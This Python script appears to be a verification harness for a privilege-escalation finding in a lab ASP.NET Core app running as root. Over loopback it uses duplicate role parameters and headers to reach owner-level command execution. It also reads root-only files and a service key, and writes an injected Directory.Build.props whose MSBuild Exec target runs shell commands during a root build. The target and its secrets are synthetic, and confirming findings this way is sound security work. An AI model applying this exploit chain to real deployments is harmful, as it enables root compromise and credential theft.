#!/usr/bin/env python3
"""EOP-029 R2 privileged-deployment arms (runs as the unprivileged GitHub runner user).

The ASP.NET Core app under test is started as root by the workflow. This script
attacks it over loopback with an ordinary tenant-zeta API key and then starts
the same app unprivileged for a direct identity comparison. Inert synthetic
secrets only; no external target.
"""
import hashlib
import http.client
import json
import os
import secrets
import shutil
import subprocess
import sys
import time
import urllib.parse

ROOT = os.environ.get("EOP_ROOT", "/opt/eop029-root")
PORT = int(os.environ.get("EOP_PORT", "5299"))
NR_DIR = "/tmp/eop029-nonroot"
NR_PORT = 5298
N = int(os.environ.get("EOP_ITER", "20"))
DLL = os.environ["EOP_DLL"]
DOTNET = os.environ.get("EOP_DOTNET") or shutil.which("dotnet")
RUN = secrets.token_hex(4)
K = {"X-Api-Key": "key-user-zeta"}
COUNTS = {}
EXPECT = {}

MSBUILD_PROPS = ('<Project><Target Name="EopR2Proof" BeforeTargets="Build">'
                 '<Exec Command="sh -c \'id -u &gt; $EOP_R2_PROOF; echo $EOP_R2_MARKER &gt;&gt; $EOP_R2_PROOF; '
                 'echo $EOP_R2_SECRET &gt;&gt; $EOP_R2_PROOF\'" /></Target></Project>')


def bump(key, cond):
    COUNTS[key] = COUNTS.get(key, 0) + (1 if cond else 0)


def get(port, path, headers=None, dup=None):
    conn = http.client.HTTPConnection("127.0.0.1", port, timeout=20)
    try:
        conn.putrequest("GET", path, skip_host=True, skip_accept_encoding=True)
        conn.putheader("Host", f"127.0.0.1:{port}")
        for k, v in (headers or {}).items():
            conn.putheader(k, v)
        for k, v in (dup or []):
            conn.putheader(k, v)
        conn.endheaders()
        r = conn.getresponse()
        return r.status, r.read().decode("utf-8", "replace")
    finally:
        conn.close()


def u(path, pairs):
    return path + "?" + urllib.parse.urlencode(pairs)


def sess_of(body):
    for part in body.split():
        if part.startswith("SESSION="):
            return part.split("=", 1)[1]
    return ""


def wait_health(port, proc=None, timeout=40):
    deadline = time.time() + timeout
    while time.time() < deadline:
        if proc is not None and proc.poll() is not None:
            raise RuntimeError(f"nonroot app exited rc={proc.returncode}")
        try:
            st, body = get(port, "/health")
            if st == 200 and body == "OK":
                return
        except Exception:
            pass
        time.sleep(0.2)
    raise RuntimeError("health timeout on port %d" % port)


def root_build(repo, proof, marker, secret):
    envp = [
        "EOP_R2_PROOF=" + proof,
        "EOP_R2_MARKER=" + marker,
        "EOP_R2_SECRET=" + secret,
        "DOTNET_CLI_TELEMETRY_OPTOUT=1",
        "DOTNET_NOLOGO=1",
    ]
    if os.environ.get("DOTNET_ROOT"):
        envp.append("DOTNET_ROOT=" + os.environ["DOTNET_ROOT"])
    p = subprocess.run(["sudo", "env"] + envp + [DOTNET, "build", "--nologo", "-v", "q"],
                       cwd=repo, stdout=subprocess.PIPE, stderr=subprocess.STDOUT,
                       text=True, timeout=240)
    return p.returncode, p.stdout


def root_arms(exp):
    zok = os.path.join(ROOT, "zeta", "ok.txt")
    rootonly = os.path.join(ROOT, "root-only", "alpha-root-secret.txt")
    hdr_role = [("X-Role", "user"), ("X-Role", "owner")]
    hdr_role_rev = [("X-Role", "owner"), ("X-Role", "user")]
    for i in range(N):
        # query role sort -> owner session -> owner export + command as root
        st, body = get(PORT, u("/api/assume/role",
                              [("role", "user"), ("role", "owner"), ("round", f"rq{i}")]), K)
        bump("root_query_role_attack_200", st == 200)
        bump("root_query_role_after_owner", "ROLE_AFTER=owner" in body)
        s = sess_of(body)
        h = dict(K); h["X-Owner-Session"] = s
        st2, b2 = get(PORT, "/api/owner/export", h)
        bump("root_query_owner_export_match", st2 == 200 and exp["owner_secret"] in b2)
        st3, b3 = get(PORT, u("/api/owner/run", [("cmd", "id -u")]), h)
        bump("root_query_owner_run_uid_0", st3 == 200 and "STDOUT=0" in b3)

        # explicit VaryByHeader sort also yields owner -> root
        st, body = get(PORT, f"/api/hdr/assume/role?round=rh{i}", K, hdr_role)
        bump("root_hdr_role_attack_200", st == 200)
        bump("root_hdr_role_after_owner", "ROLE_AFTER=owner" in body)
        s = sess_of(body)
        h = dict(K); h["X-Owner-Session"] = s
        st3, b3 = get(PORT, u("/api/owner/run", [("cmd", "id -u")]), h)
        bump("root_hdr_role_owner_run_uid_0", st3 == 200 and "STDOUT=0" in b3)

        # root-only file read (mode 0600/0700, root-owned)
        st, body = get(PORT, u("/api/files/read",
                              [("path", zok), ("path", rootonly), ("round", f"ro{i}")]), K)
        bump("root_read_root_only_200", st == 200)
        bump("root_read_root_only_match", exp["root_only_secret"] in body)

        # root-owned file write with host-verified uid 0 and content
        target = os.path.join(ROOT, "system", f"root-owned-{RUN}-{i}.txt")
        marker = f"ROOT-WRITE-{RUN}-{i}"
        st, body = get(PORT, u("/api/files/write",
                              [("path", zok), ("path", target), ("content", marker),
                               ("round", f"rw{i}")]), K)
        bump("root_write_200", st == 200)
        if os.path.exists(target):
            stt = os.stat(target)
            bump("root_write_host_uid_0", stt.st_uid == 0)
            bump("root_write_content_match", open(target).read() == marker)
        else:
            bump("root_write_host_uid_0", False)
            bump("root_write_content_match", False)

        # synthetic service credential read + use
        st, body = get(PORT, u("/api/files/read",
                              [("path", zok), ("path", os.path.join(ROOT, "service", "master.key")),
                               ("round", f"rs{i}")]), K)
        bump("root_service_read_match", st == 200 and exp["service_master"] in body)
        st, body = get(PORT, "/api/service/export", {"X-Service-Token": exp["service_master"]})
        bump("root_service_export_match", st == 200 and exp["service_export"] in body)

        # arbitrary file write -> injected MSBuild target executed by a root build
        proof = os.path.join(ROOT, "proofs", f"msbuild-atk-{RUN}-{i}.txt")
        if os.path.exists(proof):
            os.remove(proof)
        bmarker = f"ROOT-MSBUILD-RCE-{RUN}-{i}"
        bsecret = "SYNTH-ROOT-BUILD-SECRET-" + secrets.token_hex(6)
        st, body = get(PORT, u("/api/files/write",
                              [("path", zok), ("path", os.path.join(ROOT, "buildrepo", "Directory.Build.props")),
                               ("content", MSBUILD_PROPS), ("round", f"rm{i}")]), K)
        bump("root_msbuild_attack_write_200", st == 200)
        bump("root_msbuild_attack_props_selected", os.path.join(ROOT, "buildrepo", "Directory.Build.props") in body)
        rc, out = root_build(os.path.join(ROOT, "buildrepo"), proof, bmarker, bsecret)
        bump("root_msbuild_attack_build_ok", rc == 0)
        text = open(proof).read() if os.path.exists(proof) else ""
        bump("root_msbuild_attack_proof", os.path.exists(proof))
        bump("root_msbuild_attack_proof_uid_0", os.path.exists(proof) and os.stat(proof).st_uid == 0)
        bump("root_msbuild_attack_marker", bmarker in text)
        bump("root_msbuild_attack_secret", bsecret in text)

        # control: uncached write cannot select the build config; root build has no proof
        cproof = os.path.join(ROOT, "proofs", f"msbuild-ctl-{RUN}-{i}.txt")
        if os.path.exists(cproof):
            os.remove(cproof)
        ctlprops = os.path.join(ROOT, "buildrepo-ctl", "Directory.Build.props")
        st, body = get(PORT, u("/api/files/write-uncached",
                              [("path", zok), ("path", ctlprops), ("content", MSBUILD_PROPS),
                               ("round", f"rc{i}")]), K)
        bump("root_msbuild_control_write_own_200", st == 200)
        bump("root_msbuild_control_target_unchanged", "<EopR2Benign>true</EopR2Benign>" in open(ctlprops).read())
        rc, out = root_build(os.path.join(ROOT, "buildrepo-ctl"), cproof, bmarker, bsecret)
        bump("root_msbuild_control_build_ok", rc == 0)
        bump("root_msbuild_control_no_proof", not os.path.exists(cproof))

        # controls for the selector sort
        st, body = get(PORT, u("/api/assume/role-uncached",
                              [("role", "user"), ("role", "owner"), ("round", f"ru{i}")]), K)
        bump("root_control_uncached_role_user", st == 200 and "ROLE_AFTER=user" in body and sess_of(body) == "")
        st, _ = get(PORT, "/api/owner/export", K)
        bump("root_control_owner_export_403", st == 403)
        st, _ = get(PORT, u("/api/assume/role", [("role", "owner"), ("round", f"r1{i}")]), K)
        bump("root_control_single_owner_403", st == 403)
        st, _ = get(PORT, u("/api/assume/role", [("role", "owner"), ("role", "user"), ("round", f"r2{i}")]), K)
        bump("root_control_reversed_role_403", st == 403)
        st, _ = get(PORT, u("/api/tenant/secret", [("tenant", "zeta"), ("round", f"nk{i}")]))
        bump("root_control_no_key_401", st == 401)
        st, _ = get(PORT, u("/api/tenant/secret", [("tenant", "zeta"), ("round", f"wk{i}")]),
                    {"X-Api-Key": "key-wrong"})
        bump("root_control_wrong_key_401", st == 401)
        st, _ = get(PORT, u("/api/files/read",
                            [("path", os.path.join(ROOT, "service", "master.key")), ("round", f"sr{i}")]), K)
        bump("root_control_single_service_read_403", st == 403)
        absent = os.path.join(ROOT, "system", f"ctl-absent-{RUN}-{i}.txt")
        st, _ = get(PORT, u("/api/files/write-uncached",
                            [("path", zok), ("path", absent), ("content", "CTL"), ("round", f"cw{i}")]), K)
        bump("root_control_uncached_write_target_absent", st == 200 and not os.path.exists(absent))
        st, _ = get(PORT, f"/api/hdr/assume/role?round=hd{i}", K, hdr_role_rev)
        bump("root_control_hdr_reversed_403", st == 403)


def prep_nonroot_state():
    shutil.rmtree(NR_DIR, ignore_errors=True)
    exp = {
        "alpha": "SYNTH-NR-ALPHA-" + secrets.token_hex(6),
        "zeta": "SYNTH-NR-ZETA-" + secrets.token_hex(6),
        "master": "SYNTH-NR-MASTER-" + secrets.token_hex(6),
        "owner": "SYNTH-NR-OWNER-" + secrets.token_hex(6),
    }
    for d in ("zeta", "alpha", "service", "system"):
        os.makedirs(os.path.join(NR_DIR, d), exist_ok=True)
    open(os.path.join(NR_DIR, "zeta", "ok.txt"), "w").write(exp["zeta"] + "\n")
    open(os.path.join(NR_DIR, "alpha", "secret.txt"), "w").write(exp["alpha"] + "\n")
    open(os.path.join(NR_DIR, "service", "master.key"), "w").write(exp["master"] + "\n")
    open(os.path.join(NR_DIR, "service", "export-secret.txt"), "w").write("SYNTH-NR-EXPORT\n")
    open(os.path.join(NR_DIR, "service", "keys.txt"), "w").write(
        "key-user-zeta|zeta|user\nkey-user-alpha|alpha|user\n")
    open(os.path.join(NR_DIR, "system", "owner-secret.txt"), "w").write(exp["owner"] + "\n")
    return exp


def nonroot_arms(exp):
    nr = prep_nonroot_state()
    env = os.environ.copy()
    env["EOP_LAB_ROOT"] = NR_DIR
    env["EOP_URLS"] = f"http://127.0.0.1:{NR_PORT}"
    log = open("/tmp/eop029-nonroot-app.log", "ab")
    proc = subprocess.Popen(["dotnet", DLL], cwd=os.path.dirname(DLL), env=env,
                            stdout=log, stderr=subprocess.STDOUT)
    try:
        wait_health(NR_PORT, proc)
        zok = os.path.join(NR_DIR, "zeta", "ok.txt")
        rootonly = os.path.join(ROOT, "root-only", "alpha-root-secret.txt")
        uid = os.getuid()
        for i in range(N):
            st, body = get(NR_PORT, u("/api/assume/role",
                                     [("role", "user"), ("role", "owner"), ("round", f"nq{i}")]), K)
            bump("nonroot_role_attack_owner_200", st == 200 and "ROLE_AFTER=owner" in body)
            s = sess_of(body)
            h = dict(K); h["X-Owner-Session"] = s
            st2, b2 = get(NR_PORT, u("/api/owner/run", [("cmd", "id -u")]), h)
            bump("nonroot_owner_run_runner_uid", st2 == 200 and f"STDOUT={uid}" in b2)
            st, body = get(NR_PORT, u("/api/files/read",
                                     [("path", zok), ("path", rootonly), ("round", f"nr{i}")]), K)
            bump("nonroot_read_root_only_denied", st == 200 and "CONTENT=READ_ERROR" in body)
            bump("nonroot_read_root_only_no_secret", exp["root_only_secret"] not in body)
            target = os.path.join(ROOT, "root-only", f"nonroot-write-{RUN}-{i}.txt")
            st, body = get(NR_PORT, u("/api/files/write",
                                     [("path", zok), ("path", target), ("content", "NR"),
                                      ("round", f"nw{i}")]), K)
            bump("nonroot_write_root_owned_denied", "STATUS=ERR:" in body and not os.path.exists(target))
    finally:
        proc.terminate()
        try:
            proc.wait(timeout=8)
        except subprocess.TimeoutExpired:
            proc.kill(); proc.wait(timeout=5)
        log.close()


def main():
    exp = json.load(open(os.path.join(ROOT, "harness", "expected.json")))
    exp["root_only_secret"] = exp["root_only_secret"]
    def sudo_stat(path):
        p = subprocess.run(["sudo", "stat", "-c", "%a %u %n", path],
                           stdout=subprocess.PIPE, stderr=subprocess.STDOUT, text=True)
        return p.stdout.strip()

    metadata = {"run": RUN, "iterations": N, "root": ROOT,
                "app_port": PORT, "runner_uid": os.getuid(),
                "app_user": subprocess.run(["ps", "-o", "user=", "-p", open("/tmp/eop029-app.pid").read().strip()],
                                           stdout=subprocess.PIPE, text=True).stdout.strip(),
                "runner_can_stat_root_only": False,
                "root_only_stat_via_sudo": sudo_stat(os.path.join(ROOT, "root-only", "alpha-root-secret.txt")),
                "root_only_dir_stat_via_sudo": sudo_stat(os.path.join(ROOT, "root-only"))}
    root_arms(exp)
    nonroot_arms(exp)
    for key in COUNTS:
        EXPECT[key] = N
    mismatches = {k: {"got": COUNTS.get(k, 0), "expected": v} for k, v in EXPECT.items()
                  if COUNTS.get(k, 0) != v}
    out = {"metadata": metadata, "counts": COUNTS, "expected": EXPECT,
           "assertions": len(EXPECT), "assertions_failed": len(mismatches),
           "mismatches": mismatches}
    out["measurement_sha256"] = hashlib.sha256(json.dumps(out, sort_keys=True).encode()).hexdigest()
    open("/tmp/eop029-results.json", "w").write(json.dumps(out, indent=1, sort_keys=True) + "\n")
    print(json.dumps(out, indent=1, sort_keys=True))
    return 0 if not mismatches else 1


if __name__ == "__main__":
    sys.exit(main())
